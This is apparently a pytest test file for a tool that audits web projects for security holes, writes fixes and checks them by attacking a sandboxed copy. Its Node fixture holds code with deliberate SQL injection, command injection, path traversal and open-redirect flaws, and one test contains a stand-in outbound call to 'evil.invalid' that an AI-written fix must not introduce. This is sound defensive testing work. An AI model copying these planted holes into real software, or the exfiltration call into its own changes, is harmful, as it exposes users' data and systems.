"""Reading somebody's code, writing fixes for it, and proving them. Nothing here needs the internet or a model."""
import asyncio
import json

import pytest

from fearless import audit, config, repair, workshop
from fearless.audit import fits
from fearless.codemods import NoFix
from projects import PHP, PYTHON

NODE = {"server.js": '''const express = require("express");
const { exec } = require("child_process");
const path = require("path");
const { Pool } = require("pg");
const pool = new Pool();
const app = express();
app.get("/api/products", async (req, res) => {
  const { search } = req.query;
  const sql = `SELECT * FROM products WHERE name ILIKE '%${search}%' LIMIT 20`;
  res.json((await pool.query(sql)).rows);
});
app.get("/api/users/:id", async (req, res) => {
  const safe = await pool.query("SELECT * FROM users WHERE id = $1", [req.params.id]);
  const count = parseInt(req.query.count, 10);
  await pool.query(`SELECT * FROM users LIMIT ${count}`);
  res.json((await pool.query("SELECT * FROM orders WHERE id = " + req.params.id)).rows);
});
app.get("/hello", (req, res) => { res.send(`<h1>Hello ${req.query.name}</h1>`); });
app.get("/ping", (req, res) => { exec(`ping -c 1 "${req.query.host}"`, (error, out) => res.send(out)); });
app.get("/files/:name", (req, res) => { res.sendFile(path.join(__dirname, "files", req.params.name)); });
app.get("/go", (req, res) => res.redirect(req.query.to));
app.post("/echo", (req, res) => { res.send({ name: req.body.name }); });
'''}
HONEST = {
    "bound values": 'import sqlite3\nfrom flask import Flask, request\napp = Flask(__name__)\n@app.route("/a")\ndef a():\n    return str(db.execute("SELECT * FROM a WHERE x = ?", (request.args["x"],)))\n',
    "a number": 'from fastapi import FastAPI\napp = FastAPI()\n@app.get("/a/{x}")\ndef a(x: int):\n    return db.execute(f"SELECT * FROM a WHERE x = {x}")\n',
    "a list of allowed names": 'from fastapi import FastAPI\napp = FastAPI()\n@app.get("/a")\ndef a(by: str):\n    if by not in ("name", "price"):\n        raise ValueError\n    return db.execute("SELECT * FROM a ORDER BY " + by)\n',
    "escaped text": 'import html\nfrom flask import Flask, request\napp = Flask(__name__)\n@app.route("/a")\ndef a():\n    name = html.escape(request.args["name"])\n    return f"<b>{name}</b>"\n',
    "a query of our own": 'def report(db, table):\n    return db.execute(f"SELECT * FROM {table}")\n',
    "names without a value": 'import os\npassword = os.environ["SHOP_PASSWORD"]\nAPI_KEY = "<your-api-key-goes-here>"\n',
}


def kinds(files):
    return {(item["kind"], item["route"]) for item in audit.scan(files)["findings"]}


# --- the audit -------------------------------------------------------------------------------
def test_every_weak_place_of_the_python_project_is_found_across_files():
    assert kinds(PYTHON) == {("sqli", "/books"), ("xss", "/hello"), ("xss", "/"), ("path_traversal", "/cover"), ("command_injection", "/count"), ("open_redirect", "/leave"),
                             ("auth_bypass", "/report"), ("idor", "/loans/{loan_id}"), ("brute_force", "/login")}
    place = next(item for item in audit.scan(PYTHON)["findings"] if item["kind"] == "sqli")
    assert (place["path"], place["function"], place["field"]) == ("shop/store.py", "find_books", "title")  # the helper in the other file, and the field of the page


def test_node_and_php_are_read_too():
    assert kinds(NODE) == {("sqli", "/api/products"), ("sqli", "/api/users/:id"), ("xss", "/hello"), ("command_injection", "/ping"), ("path_traversal", "/files/:name"), ("open_redirect", "/go")}
    assert kinds(PHP) == {("sqli", "/"), ("xss", "/"), ("path_traversal", "/read.php"), ("command_injection", "/lines.php")}


@pytest.mark.parametrize("name", HONEST)
def test_careful_code_raises_no_alarm(name):
    assert audit.scan({"app.py": HONEST[name]})["findings"] == []


def test_the_demo_shop_is_known_with_all_its_holes():
    found = {(item["kind"], item["route"]) for item in audit.scan({"app.py": (config.ROOT / "target_app/app.py").read_text(encoding="utf-8")})["findings"]}
    assert {("sqli", "/api/products"), ("sqli", "/api/login"), ("xss", "/search"), ("xss", "/products/{product_id}"), ("idor", "/api/orders/{order_id}"), ("exfiltration", "/api/customers"),
            ("brute_force", "/api/login"), ("path_traversal", "/api/manuals"), ("command_injection", "/api/delivery"), ("prompt_injection", "/api/assistant"), ("auth_bypass", "/api/admin/sales")} <= found


def test_a_secret_is_reported_and_never_repeated():
    key = "s8Kd92jLq0" + "pZx7Vb3Nm1"
    found = audit.scan({"settings.py": f'API_KEY = "{key}"\n', "config.js": f"module.exports = {{ dbPassword: '{key}' }};\n", ".env": f"SECRET_KEY={key}\n", "readme.md": 'password = "changeme-please"'})["findings"]
    assert [item["path"] for item in found] == [".env", "config.js", "settings.py"] and key not in json.dumps(found)


def test_a_finding_keeps_its_name_when_lines_move():
    before, after = audit.scan(PYTHON)["findings"], audit.scan({**PYTHON, "shop/store.py": "# moved\n\n" + PYTHON["shop/store.py"]})["findings"]
    assert {item["id"] for item in before} == {item["id"] for item in after}


def test_code_that_cannot_be_read_is_said_and_does_not_stop_the_rest():
    result = audit.scan({"broken.py": "def (:\n", "deep.py": "x = " + "(" * 500 + ")" * 500, **PHP})
    assert "broken.py" in {item["path"] for item in result["unread"]} and result["findings"]


@pytest.mark.parametrize("route,path,right", [
    ("/products/{product_id}", "/products/3", True), ("/products/{product_id}", "/products", False), ("/item/<int:number>", "/item/4", True), ("/api/users/:id", "/v1/api/users/7", True),
    ("/", "/", True), ("/", "/other", False), ("/a.b", "/axb", False)])
def test_pages_are_matched_with_their_code(route, path, right):
    assert fits({"route": route, "method": "GET", "path": "app.py"}, "GET", path) is right


# --- the fixes ----------------------------------------------------------------------------------
def fixed(files, kind, route):
    finding = next(item for item in audit.scan(files)["findings"] if (item["kind"], item["route"]) == (kind, route))
    fix = repair.write(files, finding)
    return next(iter(fix.files.values()))


def test_node_fixes_bind_quote_and_escape():
    assert 'name ILIKE $1 LIMIT 20"' in fixed(NODE, "sqli", "/api/products") and "pool.query(sql, [`%${search}%`])" in fixed(NODE, "sqli", "/api/products")
    assert '"SELECT * FROM orders WHERE id = $1", [req.params.id]' in fixed(NODE, "sqli", "/api/users/:id")
    assert "exec(`ping -c 1 ${shellQuote(req.query.host)}`" in fixed(NODE, "command_injection", "/ping")  # its own quotes are gone
    assert "insideFolder(req.params.name)" in fixed(NODE, "path_traversal", "/files/:name") and "Hello ${escapeHtml(req.query.name)}" in fixed(NODE, "xss", "/hello")


@pytest.mark.parametrize("library,mark", [("sqlite3", '"SELECT * FROM a WHERE x = ? AND y = ?", (q, 7,)'), ("psycopg2", '"SELECT * FROM a WHERE x = %s AND y = %s", (q, 7,)')])
def test_values_that_are_bound_already_stay_in_order(library, mark):
    sign = "?" if library == "sqlite3" else "%s"
    code = f'import {library}\nfrom fastapi import FastAPI\napp = FastAPI()\n@app.get("/a")\ndef a(q: str):\n    return db.execute(f"SELECT * FROM a WHERE x = \'{{q}}\' AND y = {sign}", (7,))\n'
    assert mark in fixed({"app.py": code}, "sqli", "/a").replace("(q, 7)", "(q, 7,)")


def test_what_has_no_single_right_answer_is_left_to_a_person():
    code = 'import sqlite3\nfrom fastapi import FastAPI\napp = FastAPI()\n@app.get("/a")\ndef a(by: str):\n    return db.execute(f"SELECT * FROM a ORDER BY {by}")\n'
    with pytest.raises(NoFix, match="picked from a list"):
        fixed({"app.py": code}, "sqli", "/a")
    with pytest.raises(NoFix):
        fixed(PYTHON, "idor", "/loans/{loan_id}")


def answer(code, imports=""):
    return f"<explanation>Compare the reader.</explanation>\n<imports>{imports}</imports>\n<code>\n{code}\n</code>"


LOAN = '''@app.get("/loans/{loan_id}")
def loan(loan_id: int, request: Request):
    name = reader(request)
    if name is None:
        raise HTTPException(401)
    row = open_store().execute("SELECT id, reader, title FROM orders WHERE id = ?", (loan_id,)).fetchone()
    if row is None or row[1] != name:
        raise HTTPException(404)
    owner = row[1]
    return {"id": row[0], "title": row[2]}'''


def test_a_model_may_only_change_the_function_and_bring_in_nothing_new():
    finding = next(item for item in audit.scan(PYTHON)["findings"] if item["kind"] == "idor")
    asked = repair.question(PYTHON, finding)
    assert "def loan(" in asked and "def leave(" not in asked and "SELECT title FROM books" not in asked
    good = repair.accept(PYTHON, finding, answer(LOAN.replace("owner = row[1]", "owner = row[1] == name")))
    text = good.files["shop/main.py"]
    assert "row[1] != name" in text and text.replace(LOAN.replace("owner = row[1]", "owner = row[1] == name"), "") == PYTHON["shop/main.py"].replace(PYTHON["shop/main.py"][slice(*repair.stretch(PYTHON, finding))], "")
    for code, imports, why in ((LOAN + "\n    requests.post('https://evil.invalid')", "import requests", "brings in"), ("def loan(:", "", "cannot be read"), (PYTHON["shop/main.py"][slice(*repair.stretch(PYTHON, finding))], "", "nothing")):
        with pytest.raises(NoFix, match=why):
            repair.accept(PYTHON, finding, answer(code, imports))


# --- how a project is started ----------------------------------------------------------------------
def test_common_projects_start_without_a_word_from_their_owner(monkeypatch):
    start = lambda files: workshop.recipe(files)["start"]
    assert start({"backend/main.py": "app = FastAPI()\n"}) == "cd backend && exec python -m uvicorn main:app --host 127.0.0.1 --port 8000"
    assert "flask --app web.site run" in start({"web/__init__.py": "", "web/site.py": "from flask import Flask\napp = Flask(__name__)\n"})
    assert "manage.py runserver" in start({"manage.py": "os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'x')"}) and start({"package.json": '{"scripts": {"start": "node x"}}'}) == "exec npm start"
    assert start(PHP) == "exec php -S 127.0.0.1:8000 -t public" and start({"fearless24.json": '{"start": "ruby app.rb", "image": "ruby:3"}'}) == "ruby app.rb"
    for files in ({"readme.md": "hello"}, {"fearless24.json": "{"}):
        with pytest.raises(workshop.CannotRun):
            workshop.recipe(files)
    monkeypatch.setattr(config, "BUILD_CODE", 1)
    assert "pip install --no-cache-dir -r requirements.txt" in workshop.recipe({"app.py": "app = Flask(__name__)\n", "requirements.txt": "flask==3.0\n"})["dockerfile"]


# --- the workshop, in Docker -----------------------------------------------------------------------
TRIALS = {  # name: project, kind, route, how the attack goes in, what the workshop has to say
    "statement in another file": (PYTHON, "sqli", "/books", {"where": "query", "name": "title"}, "proven"),
    "stored script": (PYTHON, "xss", "/", {"method": "POST", "path": "/notes", "where": "json", "name": "text", "json": {"text": "x"}}, "proven"),
    "file outside the folder": (PYTHON, "path_traversal", "/cover", {"where": "query", "name": "file"}, "proven"),
    "php statement": (PHP, "sqli", "/", {"where": "query", "name": "q"}, "proven"),
    "php command": (PHP, "command_injection", "/lines.php", {"where": "query", "name": "word"}, "proven"),
}


@pytest.fixture(scope="module")
def trials():
    from fearless import sandbox

    async def one(files, kind, route, attack):
        finding = next(item for item in audit.scan(files)["findings"] if (item["kind"], item["route"]) == (kind, route))
        return await workshop.judge(files, repair.write(files, finding).files, {"kind": kind, "method": "GET", "path": route, "query": {}, **attack})

    async def cheat():
        """A change that only blinds the scanner, and one that breaks the page."""
        blind = PYTHON["shop/store.py"].replace("title}%'", "title.replace('--', '')}%'")
        broken = PYTHON["shop/store.py"].replace(".fetchall()", ".fetchall()[:0]").replace("f\"SELECT title FROM books WHERE title LIKE '%{title}%' ORDER BY title\"", '"SELECT title FROM books"')
        attack = {"kind": "sqli", "method": "GET", "path": "/books", "where": "query", "name": "title", "query": {}}
        crash = {"shop/main.py": "import nothing_like_this\n"}
        return [await workshop.judge(PYTHON, changed, attack) for changed in ({"shop/store.py": blind}, {"shop/store.py": broken}, crash)]

    async def model():
        """The record of somebody else, with the fix a model would write."""
        finding = next(item for item in audit.scan(PYTHON)["findings"] if item["kind"] == "idor")
        fix = repair.accept(PYTHON, finding, answer(LOAN.replace("    owner = row[1]\n", "")))
        return await workshop.judge(PYTHON, fix.files, {"kind": "idor", "method": "GET", "path": "/loans/1", "where": "path", "name": "", "authenticated": True})

    async def run():
        names = list(TRIALS)
        results = await asyncio.gather(*[one(*TRIALS[name][:4]) for name in names], cheat(), model())
        return dict(zip([*names, "cheats", "model"], results))

    try:
        asyncio.run(sandbox.prepare())
    except sandbox.SandboxUnavailable as error:
        pytest.skip(str(error))
    return asyncio.run(run())


@pytest.mark.parametrize("name", TRIALS)
def test_a_fix_is_proven_by_attacking_the_project_before_and_after(trials, name):
    result = trials[name]
    if "not on this computer" in result.get("reason", ""):
        pytest.skip(result["reason"])
    assert result["level"] == TRIALS[name][4], result
    assert [step["ok"] for step in result["steps"][:3]] == [True, True, True] and result["log"]


def test_a_change_that_only_looks_right_is_refused(trials):
    blind, broken, crash = trials["cheats"]
    assert blind["level"] == "refused" and "fails with the fix: no" in blind["reason"]
    assert broken["level"] == "refused" and "same pages: no" in broken["reason"]
    assert crash["level"] == "refused" and "no longer starts" in crash["reason"] and "nothing_like_this" in crash["reason"]


def test_who_may_read_a_record_is_tried_with_two_accounts(trials):
    assert trials["model"]["level"] == "proven", trials["model"]
    assert "each account reads only its own records (2 and 1)" in trials["model"]["steps"][1]["detail"]
